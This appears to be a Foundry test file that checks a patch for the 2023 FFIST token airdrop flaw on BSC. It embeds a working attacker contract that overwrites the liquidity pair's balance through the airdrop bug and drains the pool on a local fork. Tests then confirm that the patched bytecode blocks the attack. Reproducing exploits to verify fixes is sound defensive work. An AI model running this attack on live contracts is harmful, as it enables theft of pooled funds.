// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for FFIST (GoldCoin, BSC, July 2023).
//
// The fix (patch/fix.diff): _airdrop() adds 1 wei to each derived address
// (`_balances[airdropAddress] += airdropAmount`), counts it in `_tTotal` and emits it as a
// mint, instead of overwriting `_balances[airdropAddress] = 1`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/GoldCoin.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-07-FFIST_exp --match-path test/FFIST_patch.sol -vv

interface IFfistToken {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function lastAirdropAddress() external view returns (address);
}

interface IPancakePairLike {
    function sync() external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IPancakeRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IFfistToken constant WBNB = IFfistToken(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IFfistToken constant FFIST = IFfistToken(0x80121DA952A74c06adc1d7f85A237089b57AF347);
IFfistToken constant USDT = IFfistToken(0x55d398326f99059fF775485246999027B3197955);
address constant PAIR = 0x7a3Adf2F6B239E64dAB1738c695Cf48155b6e152; // token0 = USDT, token1 = FFIST
IPancakeRouterLike constant ROUTER = IPancakeRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The DeFiHackLabs attack from test/FFIST_exp.sol (testExploit / pairReserveManipulation /
/// WBNBToFFIST / FFISTToWBNB), moved into its own contract so it can run against both versions.
contract FFISTAttacker {
    function run() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        FFIST.approve(address(ROUTER), type(uint256).max);
        _swap(address(WBNB), address(USDT), address(FFIST), WBNB.balanceOf(address(this)));
        address to = address(
            uint160(address(this)) ^ (uint160(FFIST.lastAirdropAddress()) | uint160(block.number)) ^ uint160(PAIR)
        );
        FFIST.transfer(to, 0);
        IPancakePairLike(PAIR).sync();
        _swap(address(FFIST), address(USDT), address(WBNB), FFIST.balanceOf(address(this)));
    }

    function _swap(address a, address b, address c, uint256 amountIn) internal {
        address[] memory path = new address[](3);
        path[0] = a;
        path[1] = b;
        path[2] = c;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, address(this), block.timestamp);
    }
}

contract FFISTPatchTest is Test {
    uint256 constant SEED = 0.01 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x80121da952a74c06adc1d7f85a237089b57af347.hex";
    bytes32 constant SALT = keccak256("FFIST_patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_113_117);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(FFIST), "FFIST");
        vm.label(address(USDT), "USDT");
        vm.label(PAIR, "FFIST/USDT pair");
        vm.label(address(ROUTER), "Router");
    }

    function _applyPatch() internal {
        vm.etch(address(FFIST), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (FFISTAttacker attacker) {
        attacker = new FFISTAttacker{salt: SALT}();
        deal(address(WBNB), address(attacker), SEED);
        attacker.run();
    }

    function _reserves() internal view returns (uint256 usdtReserve, uint256 ffistReserve) {
        (uint112 r0, uint112 r1,) = IPancakePairLike(PAIR).getReserves();
        return (r0, r1);
    }

    /// Control: on the original code the pair's FFIST reserve is crushed and its USDT drained.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairUsdtBefore = USDT.balanceOf(PAIR);
        FFISTAttacker attacker = _attack();
        uint256 got = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB after", got, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(PAIR), 18);
        assertGt(got, 200 ether, "vulnerable FFIST should let the attacker drain the pool");
        assertLt(USDT.balanceOf(PAIR), 1 ether, "pool USDT drained");
    }

    /// The patched token: the same attack only donates 1 wei to the pair, so the pool keeps
    /// its FFIST reserve and its USDT, and the attacker ends with less than it started with.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(PAIR);
        (, uint256 ffistReserveBefore) = _reserves();
        FFISTAttacker attacker = _attack();
        uint256 got = WBNB.balanceOf(address(attacker));
        (uint256 usdtReserveAfter, uint256 ffistReserveAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker WBNB after (seed 0.01)", got, 18);
        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: pair FFIST reserve before", ffistReserveBefore, 18);
        emit log_named_decimal_uint("patched: pair FFIST reserve after", ffistReserveAfter, 18);
        assertLt(got, SEED, "attacker must not profit");
        assertGe(USDT.balanceOf(PAIR), pairUsdtBefore, "pool USDT must not be drained");
        assertGe(usdtReserveAfter, pairUsdtBefore, "USDT reserve intact");
        assertGt(ffistReserveAfter, 5_000 ether, "FFIST reserve not crushed");
    }

    /// The airdrop still runs on ordinary transfers, but it adds 1 wei to an existing holder
    /// (here the pair, targeted on purpose) instead of wiping its balance, and totalSupply
    /// grows by exactly the 4 airdropped wei.
    function test_patched_airdropAddsToExistingBalance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(FFIST), alice, 10 ether);
        uint256 pairBefore = FFIST.balanceOf(PAIR);
        uint256 supplyBefore = FFIST.totalSupply();

        address to = address(
            uint160(alice) ^ (uint160(FFIST.lastAirdropAddress()) | uint160(block.number)) ^ uint160(PAIR)
        );
        vm.prank(alice);
        FFIST.transfer(to, 0);

        assertEq(FFIST.balanceOf(PAIR), pairBefore + 1, "pair gets +1 wei, keeps its balance");
        assertEq(FFIST.totalSupply(), supplyBefore + 4, "4 airdropped wei are counted in totalSupply");
        assertEq(FFIST.balanceOf(alice), 10 ether, "zero-value transfer moves nothing");
    }

    /// Ordinary holder-to-holder transfers still work and move the right amounts.
    function test_patched_transferStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(FFIST), alice, 10 ether);

        vm.prank(alice);
        FFIST.transfer(bob, 4 ether);
        // the airdrop may add 1 wei to a derived address; alice and bob are not among them here
        assertEq(FFIST.balanceOf(alice), 6 ether, "alice debited");
        assertEq(FFIST.balanceOf(bob), 4 ether, "bob credited (no fee on wallet transfers)");
    }
}
